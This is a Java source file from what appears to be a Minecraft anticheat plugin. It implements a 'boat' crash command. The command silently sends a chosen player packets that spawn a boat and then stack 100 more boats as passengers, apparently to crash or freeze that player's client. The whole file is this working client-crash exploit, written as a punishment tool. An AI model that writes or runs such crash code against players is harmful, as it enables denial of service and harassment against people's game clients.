package dev.florium.anticheat.commands.impl.crash.impl;

import com.github.retrooper.packetevents.PacketEvents;
import com.github.retrooper.packetevents.protocol.entity.type.EntityTypes;
import com.github.retrooper.packetevents.wrapper.play.server.WrapperPlayServerSetPassengers;
import com.github.retrooper.packetevents.wrapper.play.server.WrapperPlayServerSpawnEntity;
import dev.florium.anticheat.commands.arguments.ArgumentSchema;
import dev.florium.anticheat.commands.arguments.ParsedArguments;
import dev.florium.anticheat.commands.impl.crash.ICrash;
import io.github.retrooper.packetevents.util.SpigotConversionUtil;
import org.bukkit.Location;
import org.bukkit.entity.Player;

import java.util.UUID;

public class BoatCrash implements ICrash {
    @Override
    public ArgumentSchema arguments() {
        return ArgumentSchema.empty();
    }

    @Override
    public void process(Player target, ParsedArguments args) {
        var manager = PacketEvents.getAPI().getPlayerManager();
        Location location = target.getLocation();

        int bottomBoatId = 1_000_000;

        // Нижняя лодка
        WrapperPlayServerSpawnEntity bottomBoat =
                new WrapperPlayServerSpawnEntity(
                        bottomBoatId,
                        UUID.randomUUID(),
                        EntityTypes.OAK_BOAT,
                        SpigotConversionUtil.fromBukkitLocation(location),
                        location.getYaw(),
                        0,
                        null
                );

        manager.sendPacketSilently(target, bottomBoat);

        // Игрок садится в нижнюю лодку
        manager.sendPacketSilently(
                target,
                new WrapperPlayServerSetPassengers(
                        bottomBoatId,
                        new int[]{target.getEntityId()}
                )
        );

        int previousVehicleId = target.getEntityId();

        for (int i = 0; i < 100; i++) {
            int boatId = 1_000_001 + i;

            WrapperPlayServerSpawnEntity boat =
                    new WrapperPlayServerSpawnEntity(
                            boatId,
                            UUID.randomUUID(),
                            EntityTypes.OAK_BOAT,
                            SpigotConversionUtil.fromBukkitLocation(location),
                            location.getYaw(),
                            0,
                            null
                    );

            manager.sendPacketSilently(target, boat);

            /*
             * Первая верхняя лодка садится на игрока.
             * Следующие лодки садятся на предыдущую лодку.
             */
            manager.sendPacketSilently(
                    target,
                    new WrapperPlayServerSetPassengers(
                            previousVehicleId,
                            new int[]{boatId}
                    )
            );

            previousVehicleId = boatId;
        }
    }

    @Override
    public String name() {
        return "boat";
    }
}
